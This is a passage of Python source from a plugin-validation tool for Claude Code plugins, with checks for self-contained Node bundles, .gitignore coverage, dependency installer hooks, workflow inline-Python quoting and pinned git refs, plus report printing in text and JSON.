        if not _bundle_loaders_are_modeled(text):
            return False
        specs: list[str] = []
        for call_re in (_BUNDLE_REQUIRE_CALL_RE, _BUNDLE_DYNAMIC_IMPORT_RE):
            for mo in call_re.finditer(text):
                if _bundle_match_is_text(text, mo.start()):
                    continue
                if mo.lastindex is None:
                    if text.startswith(")", mo.end()):
                        continue  # `require()` / `function __require()`: loads nothing
                    return False  # dynamic load: what it loads cannot be proven
                specs.append(mo.group(mo.lastindex))
        specs.extend(
            mo.group(1) for mo in _BUNDLE_STATIC_IMPORT_RE.finditer(text) if not _bundle_match_is_text(text, mo.start())
        )
        for spec in specs:
            if spec.startswith(("./", "../")):
                nxt = _resolve_js_relative_specifier(current.parent, spec, root_resolved)
                if nxt is None:
                    return False
                queue.append(nxt)
            elif not (spec.startswith("node:") or spec in _NODE_BUILTIN_MODULES):
                return False
    return True


def _mcp_server_configs(plugin_root: Path, manifest: dict[str, Any]) -> list[object] | None:
    """Every stdio / remote MCP server config of the plugin, or None when one source is unreadable."""
    sources: list[object] = []
    mcp_file = plugin_root / ".mcp.json"
    if mcp_file.exists():
        sources.append(mcp_file)
    declared = manifest.get("mcpServers")
    if isinstance(declared, dict):
        sources.append(declared)
    elif isinstance(declared, str):
        sources.append(plugin_root / declared)
    elif isinstance(declared, list):
        sources.extend(plugin_root / d if isinstance(d, str) else d for d in declared)
    elif declared is not None:
        return None
    servers: list[object] = []
    for src in sources:
        data: object = src
        if isinstance(src, Path):
            try:
                data = json.loads(src.read_text(encoding="utf-8"))
            except (OSError, UnicodeDecodeError, ValueError):
                return None
        if not isinstance(data, dict):
            return None
        block = data.get("mcpServers", data)
        if not isinstance(block, dict):
            return None
        servers.extend(block.values())
    return servers


def _node_runtime_is_self_contained_bundles(plugin_root: Path) -> bool:
    """True iff every Node runtime entry of the plugin is a self-contained bundle (issue #303).

    The plugin then needs no node_modules at run time, so RC-DATA-INSTALLER-001 has nothing
    to ask for even when package.json still lists the bundled packages as `dependencies`.
    ALL of these must hold, else False (the WARNING stays):

    1. At least one stdio MCP server (``.mcp.json`` or plugin.json ``mcpServers``), and
       every one runs ``node ${CLAUDE_PLUGIN_ROOT}/<file>.js|mjs|cjs`` (the script as the
       first argument, an in-root regular file), with no NODE_OPTIONS / NODE_PATH in its
       env. A remote (url-only) server loads no local code and is skipped.
    2. Each such script passes ``_bundle_is_self_contained``.
    3. No surface this proof does not model: no hooks config (hooks/hooks.json,
       .claude-plugin/hooks/hooks.json, plugin.json ``hooks``), no ``lspServers`` /
       ``monitors`` in plugin.json, no ``.lsp.json``, ``monitors/``, ``bin/`` or
       root ``settings.json``.
    4. Under skills/, commands/, agents/ and output-styles/: no JS / TS file other than a
       proven entry, and no text naming a JS runtime (node, npx, tsx, bun, bunx, deno,
       ts-node) except `node` on a proven entry.
    """
    root_resolved = plugin_root.resolve()
    manifest: dict[str, Any] = {}
    manifest_file = plugin_root / ".claude-plugin" / "plugin.json"
    if manifest_file.exists():
        try:
            loaded = json.loads(manifest_file.read_text(encoding="utf-8"))
        except (OSError, UnicodeDecodeError, ValueError):
            return False
        if not isinstance(loaded, dict):
            return False
        manifest = loaded
    if any(k in manifest for k in ("hooks", "lspServers", "monitors")):
        return False
    for unmodeled in ("hooks/hooks.json", ".claude-plugin/hooks/hooks.json", ".lsp.json", "monitors", "bin", "settings.json"):
        if (plugin_root / unmodeled).exists():
            return False
    servers = _mcp_server_configs(plugin_root, manifest)
    if not servers:
        return False
    entries: set[Path] = set()
    for server in servers:
        if not isinstance(server, dict):
            return False
        if "command" not in server and isinstance(server.get("url"), str):
            continue
        args = server.get("args")
        env = server.get("env", {})
        if server.get("command") != "node" or not isinstance(args, list) or not args or not isinstance(args[0], str):
            return False
        if not isinstance(env, dict) or "NODE_OPTIONS" in env or "NODE_PATH" in env:
            return False
        entry = _bundle_entry_path(args[0], root_resolved)
        if entry is None:
            return False
        entries.add(entry)
    if not entries or not all(_bundle_is_self_contained(e, root_resolved) for e in entries):
        return False
    scanned = 0
    for surface in ("skills", "commands", "agents", "output-styles"):
        base = plugin_root / surface
        if not base.is_dir():
            continue
        for path in sorted(base.rglob("*")):
            if not path.is_file():
                continue
            scanned += 1
            if scanned > _BUNDLE_SURFACE_MAX_FILES:
                return False
            if path.suffix.lower() in _BUNDLE_SURFACE_CODE_SUFFIXES:
                try:
                    if path.resolve() not in entries:
                        return False
                except (OSError, RuntimeError):
                    return False
                continue
            try:
                if path.stat().st_size > _BUNDLE_SURFACE_MAX_FILE_BYTES:
                    return False
                text = path.read_text(encoding="utf-8", errors="replace")
            except OSError:
                return False
            for mo in _SURFACE_JS_RUNNER_RE.finditer(text):
                if mo.group(1) != "node" or _bundle_entry_path(mo.group(2).strip("`"), root_resolved) not in entries:
                    return False
    return True


# Lane C review C6: real Claude Code cache paths under .claude/ (the local settings file and
# the worktrees directory). The .claude category counts as covered by child rules only when
# git ignores EVERY one of them; never a probe-only name a rule could target alone.
_CLAUDE_CACHE_CHILD_PROBES: tuple[str, ...] = (".claude/settings.local.json", ".claude/worktrees/")

def validate_gitignore(plugin_root: Path, report: ValidationReport) -> None:
    """Validate that the plugin has a .gitignore with essential patterns.

    Checks that cache files, build artifacts, temp files, secrets,
    and virtual environments are properly ignored — **but only for
    artifacts that actually exist in the plugin**. Missing coverage for
    a folder that does not exist is not a finding; the gitignore
    bootstrap rule (agent-reports-location.md) is lazy — agents add
    entries at the point they're about to write, not eagerly.
    """
    gitignore_path = plugin_root / ".gitignore"

    if not gitignore_path.exists():
        report.major(
            "No .gitignore file found — cache files, build artifacts, and secrets may be accidentally included in the plugin"
        )
        return

    try:
        content = gitignore_path.read_text(encoding="utf-8")
    except (OSError, UnicodeDecodeError) as e:
        report.minor(f"Could not read .gitignore: {e}")
        return

    # Strip comments and empty lines for pattern matching
    lines = [line.strip() for line in content.splitlines() if line.strip() and not line.strip().startswith("#")]
    missing_categories: list[tuple[str, str]] = []

    for patterns, description, severity in EXPECTED_GITIGNORE_CATEGORIES:
        # Issue #120: the `.claude/` cache-dir category is unsatisfiable when the
        # plugin deliberately tracks content under `.claude/` (no gitignore can
        # both ignore the bare `.claude` dir AND keep a tracked subtree under it).
        # Tracked content proves intent — treat the category as satisfied. Scoped
        # strictly to the `.claude` category so no other category's logic changes.
        if patterns == [".claude"] and _claude_dir_has_tracked_content(plugin_root):
            continue
        # Only flag if the gitignore misses this category AND the artifact
        # actually exists in the plugin. Don't speculate about future files.
        # Issue #317: `.claude/*` (+ a `!.claude/<keep>/` negation) ignores every cache
        # FILE but not the bare `.claude` entry, so `git check-ignore .claude` misses it.
        # For this category the children are probed too; any other category is unchanged.
        # Lane C review C6: the child probe was the probe-only name `.claude/__cpv_probe__`,
        # which a rule matching only that name (`.claude/__cpv_probe__`, `.claude/_*`) satisfied
        # while `.claude/settings.local.json` stayed tracked. The children are now REAL Claude
        # Code cache paths and EACH must be ignored (separate calls: check-ignore --stdin is
        # any-of), so `.claude/*.json` alone still fires.
        if patterns == [".claude"]:
            covered = _gitignore_covers_category(plugin_root, patterns, lines) or all(
                _gitignore_covers_category(plugin_root, [child], lines) for child in _CLAUDE_CACHE_CHILD_PROBES
            )
        else:
            covered = _gitignore_covers_category(plugin_root, patterns, lines)
        if covered:
            continue
        if _category_has_matching_artifact(plugin_root, patterns):
            missing_categories.append((description, severity))

    if not missing_categories:
        report.passed(".gitignore covers all expected categories for artifacts present in the plugin")
    else:
        for description, severity in missing_categories:
            getattr(report, severity)(f".gitignore missing coverage for: {description}")

    # Check for common anti-patterns in .gitignore
    # Ignoring the entire plugin source is almost certainly wrong
    if "*.py" in lines or "*.js" in lines or "*.ts" in lines:
        report.major(
            ".gitignore ignores all source files (*.py, *.js, or *.ts) — this will exclude plugin code from distribution"
        )

    # Scan for actual venv directories by structure (any name, not just .venv/venv)
    # BUG FIX: previous substring match `dirname in line` falsely reported that a
    # venv named `venv/` was covered when the gitignore only contained `.venv/`,
    # because "venv" is a substring of ".venv". Use fnmatch against the normalised
    # pattern body so exact directory names are required (glob still supported).
    def _gitignore_covers(name: str, gitignore_lines: list[str]) -> bool:
        lower_name = name.lower()
        for raw in gitignore_lines:
            # Strip negation marker, leading slash, and trailing slash — gitignore
            # semantics: `/foo/` and `foo/` both mean "dir named foo". We don't
            # need full gitignore semantics here, just an exact/glob name check.
            pat = raw.strip()
            if pat.startswith("!"):
                pat = pat[1:]
            pat = pat.lstrip("/").rstrip("/")
            if not pat:
                continue
            if fnmatch.fnmatch(lower_name, pat.lower()):
                return True
        return False

    for item in plugin_root.iterdir():
        if item.is_dir() and _is_python_venv(item):
            dirname = item.name
            # Check if this specific directory is covered by .gitignore
            if not _gitignore_covers(dirname, lines):
                report.major(
                    f"Virtual environment '{dirname}/' detected (contains pyvenv.cfg) but not covered by .gitignore. Add '{dirname}/' to .gitignore."
                )

    # Check for bundled dependency directories that should be installed at runtime
    # in ${CLAUDE_PLUGIN_DATA} instead of shipped inside the plugin root.
    # ${CLAUDE_PLUGIN_ROOT} is wiped on every plugin update; ${CLAUDE_PLUGIN_DATA} persists.
    # Skip this check in development mode (.git present = source repo, not installed plugin).
    is_dev_mode = (plugin_root / ".git").exists()
    if not is_dev_mode:
        bundled_dep_dirs = {"node_modules", ".venv", "venv", "vendor", "__pypackages__"}
        for item in plugin_root.iterdir():
            if item.is_dir() and item.name.lower() in bundled_dep_dirs:
                report.warning(
                    f"Bundled dependency directory '{item.name}/' found inside plugin root. "
                    "This directory will be lost on every plugin update because ${{CLAUDE_PLUGIN_ROOT}} is replaced. "
                    "Use a SessionStart hook to install dependencies into ${{CLAUDE_PLUGIN_DATA}} instead — "
                    "see https://code.claude.com/docs/en/plugins-reference#persistent-data-directory",
                )

    # Check that Node.js plugins wire a SessionStart installer hook.
    # Plugins that ship `package.json`/`package-lock.json`/`pnpm-lock.yaml`/
    # `yarn.lock`/`bun.lock` need their `node_modules/` installed at
    # runtime — and the only durable place to install them is
    # ${CLAUDE_PLUGIN_DATA}, because ${CLAUDE_PLUGIN_ROOT} is wiped on
    # every plugin update.
    #
    # We narrow this advisory to Node.js because:
    #   - Python plugins typically run via `uv run`, which auto-provisions
    #     deps from pyproject.toml lazily (no SessionStart needed).
    #   - Rust/Go plugins typically `cargo build`/`go install` lazily.
    #   - Node.js is the only ecosystem where the dependency resolver
    #     refuses to run lazily — `require()` looks up `node_modules/`
    #     in the running process's directory tree, so the install MUST
    #     happen ahead of the first import.
    #
    # This rule fires in BOTH dev mode and packaged mode — the
    # missing-installer case is a design mistake, not a packaging
    # mistake, and the dev tree is the right place to catch it before
    # publish.
    node_manifests: tuple[str, ...] = (
        "package.json",
        "package-lock.json",
        "pnpm-lock.yaml",
        "yarn.lock",
        "bun.lock",
    )
    matched_manifests: list[str] = [m for m in node_manifests if (plugin_root / m).is_file()]
    # Issue #303: a package.json that parses and declares no runtime deps (every
    # package under devDependencies, e.g. inlined in a committed bundle) has nothing to
    # install. _package_json_declares_runtime_deps fails closed on every other shape.
    has_runtime_deps = bool(matched_manifests) and _package_json_declares_runtime_deps(plugin_root)

    if has_runtime_deps:
        # Look for a SessionStart hook in either of the two valid hook
        # locations. The hook command must mention an installer command
        # AND target ${CLAUDE_PLUGIN_DATA} for the install destination.
        hook_files = [
            plugin_root / "hooks" / "hooks.json",
            plugin_root / ".claude-plugin" / "hooks" / "hooks.json",
        ]
        installer_keywords = re.compile(
            r"(npm\s+(ci|install)|pnpm\s+install|yarn\s+install|bun\s+install|"
            r"pip\s+install|uv\s+(pip\s+install|sync)|cargo\s+(build|install)|"
            r"go\s+(install|build))",
            re.IGNORECASE,
        )
        plugin_data_env_name = "CLAUDE_PLUGIN_DATA"
        installer_found = False
        for hook_file in hook_files:
            if not hook_file.is_file():
                continue
            try:
                hook_content = hook_file.read_text(encoding="utf-8", errors="replace")
            except OSError:
                continue
            # Cheap textual check — full JSON parsing happens in validate_hook.
            # We just need to know whether the file mentions both an installer
            # command AND ${CLAUDE_PLUGIN_DATA}, anywhere inside a SessionStart
            # block.
            if (
                "SessionStart" in hook_content
                and plugin_data_env_name in hook_content
                and installer_keywords.search(hook_content)
            ):
                installer_found = True
                break
            # Issue #305: a hooks module (mod) declared by `modules` that installs into
            # ${CLAUDE_PLUGIN_DATA} is an installer too. Static text of the module and
            # its in-root relative imports only; nothing is loaded or run.
            if _hooks_module_installs_into_data(plugin_root, hook_file, installer_keywords):
                installer_found = True
                break

        # Issue #303: every Node runtime entry point is a self-contained bundle (its
        # runtime deps inlined by a bundler), so nothing needs installing. Static text
        # proof only; any surface it does not model keeps the WARNING.
        if not installer_found and not _node_runtime_is_self_contained_bundles(plugin_root):
            manifests_str = ", ".join(matched_manifests)
            report.warning(
                f"[RC-DATA-INSTALLER-001] Plugin declares runtime dependencies in "
                f"{manifests_str} but has no SessionStart hook installing them into "
                "${CLAUDE_PLUGIN_DATA}. Without one, the plugin either has to bundle "
                "node_modules/site-packages (which inflates the install + gets wiped on every "
                "plugin update because ${CLAUDE_PLUGIN_ROOT} is replaced wholesale), or it "
                "depends on the user having the tooling globally installed (fragile). The "
                "canonical pattern is a SessionStart hook that runs `npm ci --prefix "
                "$CLAUDE_PLUGIN_DATA` (or `uv pip install --target $CLAUDE_PLUGIN_DATA/...` "
                "for Python, etc.) on first session and is a no-op afterwards. See "
                "https://code.claude.com/docs/en/plugins-reference#persistent-data-directory. "
                "Packages that are only inputs of a committed bundle belong in devDependencies, "
                "not dependencies (issue #303)."
            )

    # Check that no script / hook / config file references
    # ${CLAUDE_PLUGIN_ROOT}/<dep-dir>/ — that path is wiped on every update.
    # Mutable state belongs in ${CLAUDE_PLUGIN_DATA}/.
    #
    # Markdown files are EXCLUDED from this scan: they are documentation
    # that often quotes both correct and incorrect patterns side-by-side
    # (e.g. cpv-plugin-diagnoser-agent.md has rule descriptions that LITERALLY
    # contain the bad pattern as the thing being detected). Quoting an
    # anti-pattern is fine; we only flag actual code that ships the
    # anti-pattern.
    plugin_root_dep_re = re.compile(
        r"\$\{?CLAUDE_PLUGIN_ROOT\}?/(node_modules|\.venv|venv|vendor|site-packages|target|__pypackages__)\b"
    )
    code_extensions = {".py", ".sh", ".js", ".ts", ".mjs", ".cjs", ".json", ".yml", ".yaml", ".toml"}
    scan_dirs = [
        plugin_root / "scripts",
        plugin_root / "hooks",
        plugin_root / "git-hooks",
        plugin_root,  # for top-level config files like .mcp.json
    ]
    for scan_dir in scan_dirs:
        if not scan_dir.is_dir():
            continue
        for f in scan_dir.rglob("*"):
            if not f.is_file():
                continue
            if f.suffix.lower() not in code_extensions:
                continue
            # Skip files inside node_modules / .venv / vendor / etc. (we don't
            # care about third-party code) and inside `_dev` working dirs.
            try:
                rel_parts = f.relative_to(plugin_root).parts
            except ValueError:
                continue
            # Skip third-party / build dirs (we don't audit code we don't own)
            # AND skip tests/ — test files often embed the very anti-patterns
            # they exist to detect, as fixtures. Same idea as why
            # validate_security skips test files for password / token regexes.
            if any(
                p
                in {
                    "node_modules",
                    ".venv",
                    "venv",
                    "vendor",
                    "__pypackages__",
                    "target",
                    "build",
                    "dist",
                    "_dev",
                    "tests",
                    "tests_dev",
                }
                or p.endswith("_dev")
                for p in rel_parts
            ):
                continue
            try:
                text = f.read_text(encoding="utf-8", errors="replace")
            except OSError:
                continue
            for match in plugin_root_dep_re.finditer(text):
                rel = str(f.relative_to(plugin_root))
                line_no = text[: match.start()].count("\n") + 1
                report.major(
                    f"[RC-DATA-WRONG-ROOT-001] {rel}:{line_no} references "
                    f"${{CLAUDE_PLUGIN_ROOT}}/{match.group(1)}/ — that path is wiped on "
                    f"every plugin update. Use ${{CLAUDE_PLUGIN_DATA}}/{match.group(1)}/ "
                    "instead, and install via a SessionStart hook.",
                    file=rel,
                    line=line_no,
                )

    # Check that non-plugin artifacts that may exist are ignored
    # Look for actual artifacts in the tree that should be gitignored
    artifact_patterns = {
        "*.pyc": "Compiled Python files",
        ".DS_Store": "macOS metadata",
        "Thumbs.db": "Windows metadata",
    }
    for pattern_glob, desc in artifact_patterns.items():
        # Use gitignore-aware rglob — only find artifacts NOT covered by .gitignore
        if _gi:
            # TRDD-AQDK6633: this asks what .gitignore COVERS, so it reads .gitignore even where the shared filter
            # ignores nothing; otherwise an ignored file would be reported as not ignored.
            matches = list(GitignoreFilter(plugin_root).rglob(pattern_glob))
        else:
            matches = list(plugin_root.rglob(pattern_glob))
        if matches:
            sample = matches[0].relative_to(plugin_root)
            report.warning(f"Found {len(matches)} {desc} file(s) (e.g. {sample}) that are not gitignored")


# Regex to find inline Python blocks inside YAML: `python3 -c "..."`  or `python -c "..."`
# Captures the Python code string passed to -c.
_YAML_INLINE_PYTHON_RE = re.compile(
    r'python3?\s+-c\s+"([^"]*(?:"[^"]*"[^"]*)*)"',
    re.DOTALL,
)

# Dangerous pattern: dict["key"] or dict['key'] inside an f-string.
# In YAML inline Python the shell strips the inner quotes, causing NameError.
# Matches: {expr["key"]}, {expr['key']}, {expr.method()["key"]} etc.
_FSTRING_DICT_BRACKET_RE = re.compile(
    r"""\{[^}]*\[["'][^"']+["']\][^}]*\}""",
)


def validate_workflow_inline_python(plugin_root: Path, report: ValidationReport) -> None:
    """Scan GitHub Actions workflow files for dangerous inline Python patterns.

    When a YAML workflow uses ``python3 -c "..."`` (double-quoted shell string),
    dict bracket access like source["repo"] inside f-strings will fail at
    runtime because the shell strips the inner double quotes before Python
    sees the code.  Python then interprets the bare word as an undefined
    variable name, causing NameError.

    This validator catches that pattern and reports it as MAJOR.
    """
    workflows_dir = plugin_root / ".github" / "workflows"
    if not workflows_dir.is_dir():
        return

    yaml_files = list(workflows_dir.glob("*.yml")) + list(workflows_dir.glob("*.yaml"))
    if not yaml_files:
        return

    found_any = False
    for yaml_path in yaml_files:
        try:
            content = yaml_path.read_text(encoding="utf-8")
        except (OSError, UnicodeDecodeError):
            continue

        rel_path = str(yaml_path.relative_to(plugin_root))

        # Find all inline Python blocks
        for match in _YAML_INLINE_PYTHON_RE.finditer(content):
            python_code = match.group(1)
            block_start_offset = match.start()

            # Search for f-strings with dict bracket access
            for bad_match in _FSTRING_DICT_BRACKET_RE.finditer(python_code):
                abs_offset = block_start_offset + bad_match.start()
                line_num = content[:abs_offset].count("\n") + 1
                snippet = bad_match.group(0)
                found_any = True
                report.major(
                    f"Inline Python uses dict bracket access in f-string: {snippet} -- shell quoting will strip inner quotes causing NameError. Extract value into a local variable first.",
                    rel_path,
                    line_num,
                )

    if not found_any and yaml_files:
        report.passed(f"No inline Python quoting issues in {len(yaml_files)} workflow file(s)")


# =============================================================================
# Publish-gate enforcement of a RESOLVABLE CPV git ref (TRDD-35BN0TEI)
# =============================================================================
# A plugin migrated by an OLD CPV (<=v2.137, pre-#139) pins
# `git+https://github.com/Emasoft/claude-plugins-validation@main` in its
# `.github/workflows/*.yml`. CPV's default branch is `master`, so `@main` does
# NOT exist: the GitHub runner's `uvx --from git+...@main` 404s
# (`Git operation failed / Updating ... (main)`) and the workflow red-CIs
# forever. The CIP-6 detector (cpv_ci_parity_checks) and the `repin_stale_cpv_ref`
# fixer (standardize_plugin) already encode this rule, but BOTH live OUTSIDE the
# publish gate -- so a `@main` workflow passed `validate_plugin --strict`
# (publish.py Gate 3) and got pushed anyway, red-CIing post-push. This validator
# closes that hole: the SAME rule, enforced by the gate the publish pipeline
# already runs, so a stale ref BLOCKS the publish instead. The fix is the existing
# `standardize --fix` (repins in place) or the PyPI fetch form.
#
# THIS RULE IS DUPLICATED IN THREE PLACES (kept in sync BY CONSTRUCTION, not by
# import -- matching the established standardize<->CIP-6 design). KEEP IDENTICAL:
#   1. scripts/cpv_ci_parity_checks.py  (_is_resolvable_cpv_ref / CIP-6 detector)
#   2. scripts/standardize_plugin.py    (_cpv_ref_is_valid / repin_stale_cpv_ref)
#   3. HERE                             (_cpv_workflow_ref_is_valid / this gate)
# (SSOT consolidation into one shared helper is a noted follow-up; TRDD-35BN0TEI.)
# re2-safe: only character classes, anchors, bounded quantifiers -- no lookaround.
_CPV_REF_PIN_RE = re.compile(
    r"git\+https://github\.com/Emasoft/claude-plugins-validation(?:\.git)?@(?P<ref>[^\s'\"#]+)"
)
_CPV_VALID_SEMVER_TAG_RE = re.compile(r"^v\d+\.\d+\.\d+(?:[-+][0-9A-Za-z.+-]+)?$")
_CPV_VALID_SHA_RE = re.compile(r"^[0-9a-fA-F]{7,40}$")


def _cpv_workflow_ref_is_valid(ref: str) -> bool:
    """Return True when ``ref`` is a CPV git ref that actually resolves.

    Valid = ``master`` (CPV's default branch), a ``v<semver>`` tag, or a 7-40 hex
    commit SHA. Everything else (``main`` / ``develop`` / ``HEAD`` / a branch
    name) does not resolve on the runner and red-CIs. EXACT copy of the CIP-6 /
    repin rule (see the three-way sync note above).
    """
    if ref == "master":
        return True
    if _CPV_VALID_SEMVER_TAG_RE.match(ref):
        return True
    return bool(_CPV_VALID_SHA_RE.match(ref))


def validate_workflow_cpv_ref(plugin_root: Path, report: ValidationReport) -> None:
    """Block a STALE/INVALID CPV git ref pinned in a workflow (TRDD-35BN0TEI).

    Scans ``.github/workflows/*.yml|*.yaml`` for a
    ``git+https://github.com/Emasoft/claude-plugins-validation[.git]@<ref>`` pin
    and reports MAJOR when ``<ref>`` does not resolve (anything but ``master`` /
    a ``v<semver>`` tag / a 7-40 hex SHA). MAJOR blocks ``--strict``, so
    ``publish.py`` Gate 3 refuses to ship a `@main`-pinned pipeline that would
    red-CI on the runner. A correctly-pinned workflow -- or one with no
    ``git+...@`` CPV pin at all (e.g. a local-script invocation) -- produces
    ZERO findings: two-sided by construction.

    Scopes to workflow CONTENT only (never the install slug), so it fires the
    same on a fresh pre-publish source as on an installed plugin.
    """
    workflows_dir = plugin_root / ".github" / "workflows"
    if not workflows_dir.is_dir():
        return

    yaml_files = list(workflows_dir.glob("*.yml")) + list(workflows_dir.glob("*.yaml"))
    if not yaml_files:
        return

    found_any = False
    for yaml_path in sorted(yaml_files):
        try:
            content = yaml_path.read_text(encoding="utf-8")
        except (OSError, UnicodeDecodeError):
            continue
        rel_path = str(yaml_path.relative_to(plugin_root))
        for match in _CPV_REF_PIN_RE.finditer(content):
            ref = match.group("ref")
            if _cpv_workflow_ref_is_valid(ref):
                continue
            line_num = content[: match.start()].count("\n") + 1
            found_any = True
            report.major(
                f"Workflow pins a non-resolvable CPV ref `@{ref}` "
                f"(git+https://github.com/Emasoft/claude-plugins-validation@{ref}) -- CPV's "
                f"default branch is `master`, so `uvx --from git+...@{ref}` 404s on the runner "
                f"and the workflow red-CIs. Re-pin to a `@v<semver>` tag (the canonical form the "
                f"generator emits), `@master`, or a commit SHA -- run `standardize --fix` to "
                f"repin in place.",
                rel_path,
                line_num,
            )

    if not found_any and yaml_files:
        report.passed(f"All CPV workflow refs resolve in {len(yaml_files)} workflow file(s)")


def print_results(report: ValidationReport, verbose: bool = False, strict: bool = False) -> None:
    """Print validation results in human-readable format.

    ``strict`` mirrors the CLI ``--strict`` flag. When set, the verdict banner
    is computed from ``exit_code_strict()`` (which blocks on NIT) so the
    printed banner agrees with the process exit code — otherwise a NIT-only
    strict run would print "All checks passed" while exiting 4 (NIT-block),
    contradicting itself for the reader/CI.
    """
    colors = COLORS

    counts = {"CRITICAL": 0, "MAJOR": 0, "MINOR": 0, "NIT": 0, "WARNING": 0, "INFO": 0, "PASSED": 0}
    for r in report.results:
        counts[r.level] += 1

    print("\n" + "=" * 60)
    print("Plugin Validation Report")
    print("=" * 60)

    print("\nSummary:")
    print(f"  {colors['CRITICAL']}CRITICAL: {counts['CRITICAL']}{colors['RESET']}")
    print(f"  {colors['MAJOR']}MAJOR:    {counts['MAJOR']}{colors['RESET']}")
    print(f"  {colors['MINOR']}MINOR:    {counts['MINOR']}{colors['RESET']}")
    print(f"  {colors['NIT']}NIT:      {counts['NIT']}{colors['RESET']}")
    print(f"  {colors['WARNING']}WARNING:  {counts['WARNING']}{colors['RESET']}")
    if verbose:
        print(f"  {colors['INFO']}INFO:     {counts['INFO']}{colors['RESET']}")
        print(f"  {colors['PASSED']}PASSED:   {counts['PASSED']}{colors['RESET']}")

    print("\nDetails:")
    for r in report.results:
        if r.level == "PASSED" and not verbose:
            continue
        if r.level == "INFO" and not verbose:
            continue

        color = colors[r.level]
        reset = colors["RESET"]
        file_info = f" ({r.file})" if r.file else ""
        line_info = f":{r.line}" if r.line else ""
        print(f"  {color}[{r.level}]{reset} {r.message}{file_info}{line_info}")

    print("\n" + "-" * 60)
    # Under --strict the displayed verdict MUST match the strict exit code
    # (which blocks on NIT); otherwise a NIT-only strict run prints "passed"
    # while exiting non-zero.
    verdict_code = report.exit_code_strict() if strict else report.exit_code
    if verdict_code == 0:
        print(f"{colors['PASSED']}✓ All checks passed{colors['RESET']}")
    elif verdict_code == 1:
        print(f"{colors['CRITICAL']}✗ CRITICAL issues found - plugin will not work{colors['RESET']}")
    elif verdict_code == 2:
        print(f"{colors['MAJOR']}✗ MAJOR issues found - significant problems{colors['RESET']}")
    elif verdict_code == 3:
        print(f"{colors['MINOR']}! MINOR issues found - may affect UX{colors['RESET']}")
    else:  # EXIT_NIT (4) — only reachable under --strict
        print(f"{colors['NIT']}! NIT issues found - blocked by --strict{colors['RESET']}")

    # Machine-readable summary for CI/CD parsing
    print(
        f"SUMMARY: CRITICAL={counts['CRITICAL']} MAJOR={counts['MAJOR']} MINOR={counts['MINOR']} NIT={counts['NIT']} WARNING={counts['WARNING']}"
    )

    print()

    # Security-gate banners (Gate A — execution-class / Gate B — leaks+harden).
    # RT4-plugin-gate-weaker-than-security: the plugin gate now runs an
    # execution-class security pass, so the Gate-A "Devitalize" banner must be
    # reachable HERE (the user-facing host of that banner) — not only from the
    # standalone `security` subcommand. Mirrors print_compact_summary: when a
    # gate fires, render its banner (it already points at the right WORK agent)
    # and SKIP the generic fixer block to avoid double-pointing at a fixer.
    # Purely additive informational text — never mutates a count or the exit
    # code (the banner explains an already-INVALID verdict, it does not invent
    # one). No-op when no execution-class / leak finding is present.
    from cpv_validation_common import (
        _classify_security_buckets,
        _print_fixer_recommendation,
        _print_security_gate_banners,
    )

    if _classify_security_buckets(report):
        _print_security_gate_banners(report, None)
    else:
        _print_fixer_recommendation(report, None)


def print_json(report: ValidationReport, *, git_distrusted: bool = False) -> None:
    """Print validation results as JSON. ``git_distrusted`` adds that key (TRDD-AQDK6633 confirmation)."""
    output = {
        "exit_code": report.exit_code,
        "counts": {
            "critical": sum(1 for r in report.results if r.level == "CRITICAL"),
            "major": sum(1 for r in report.results if r.level == "MAJOR"),
            "minor": sum(1 for r in report.results if r.level == "MINOR"),
            "nit": sum(1 for r in report.results if r.level == "NIT"),
            "warning": sum(1 for r in report.results if r.level == "WARNING"),
            "info": sum(1 for r in report.results if r.level == "INFO"),
            "passed": sum(1 for r in report.results if r.level == "PASSED"),
        },
        "results": [
            {
                "level": r.level,
                "message": r.message,
                "file": r.file,
                "line": r.line,
                # Additive fix-routing metadata (Phase 2, TRDD-GVMOKJBB): forward
                # the fixable/fix_id SSOT so cpv_fix_ledger's MECH bucket and
                # cpv_codemod's `apply --json` can consume it. Emitted ONLY when
                # set (mirroring ValidationResult.to_dict), so a NON-fixable
                # finding's dict is byte-identical to before — the 4 keys above,
                # always present. Without this forward, a validator can TAG a
                # finding fixable but the tag is silently dropped here and never
                # reaches the JSON consumer (this emitter had drifted from the
                # schema, dropping fixable/fix_id/category/suggestion/phase).
                **({"fixable": True} if r.fixable else {}),
                **({"fix_id": r.fix_id} if (r.fixable and r.fix_id) else {}),
            }
            for r in report.results
        ],
    }
    # RT4-plugin-gate-weaker-than-security — additive, machine-observable
    # security-gate signal mirroring validate_security's --json contract
    # (#70-A). The human banner ASCII is NEVER printed under --json (stdout must
    # stay pure JSON); consumers learn which gate fired from this object. Purely
    # derived from the already-built report — changes no count and no exit code.
    from cpv_validation_common import _classify_security_buckets

    _gate_buckets = _classify_security_buckets(report)
    output["security_gates"] = {
        "A": "A" in _gate_buckets,
        "B": "B" in _gate_buckets,
        "C": "C" in _gate_buckets,
        "devitalize_recommended": "A" in _gate_buckets,
        "leaks_preventer_recommended": bool(_gate_buckets & {"B", "C"}),
    }
    if git_distrusted:
        output["git_distrusted"] = True
    print(json.dumps(output, indent=2))


def validate_md_content_references(plugin_root: Path, report: ValidationReport) -> None:
    """Validate file path references and URLs inside all .md files in the plugin.

    Scans commands/, agents/, skills/, README.md for:
    - Broken file path references (markdown links and backtick paths)
    - Dead URLs (HTTP HEAD check with sanitization)
    """
    # Collect all .md files to check (excluding tests/, _dev/ dirs, and CHANGELOG)
    md_files: list[Path] = []

    # README.md at root
    readme = plugin_root / "README.md"
    if readme.exists():
        md_files.append(readme)

    # Commands
    commands_dir = plugin_root / "commands"
    if commands_dir.is_dir():
        md_files.extend(commands_dir.glob("*.md"))

    # Agents
    agents_dir = plugin_root / "agents"
    if agents_dir.is_dir():
        md_files.extend(agents_dir.glob("*.md"))

    # Skills (SKILL.md + references/*.md). EXEMPT vendor-doc references
    # — those are canonical embedded copies fetched from code.claude.com,
    # and their cross-links use `/en/...` paths that target other Claude
    # docs, not files inside the plugin. We keep them byte-identical to
    # the upstream so doc updates produce clean diffs.
    VENDOR_DOC_NAMES = {"plugins-reference.md", "skills-reference.md"}
    skills_dir = plugin_root / "skills"
    if skills_dir.is_dir():
        for skill_dir in skills_dir.iterdir():
            if skill_dir.is_dir():
                skill_md = skill_dir / "SKILL.md"
                if skill_md.exists():
                    md_files.append(skill_md)
                refs_dir = skill_dir / "references"
                if refs_dir.is_dir():
                    md_files.extend(f for f in refs_dir.glob("*.md") if f.name not in VENDOR_DOC_NAMES)

    if not md_files:
        return

    report.info(f"Checking content references in {len(md_files)} .md file(s)")

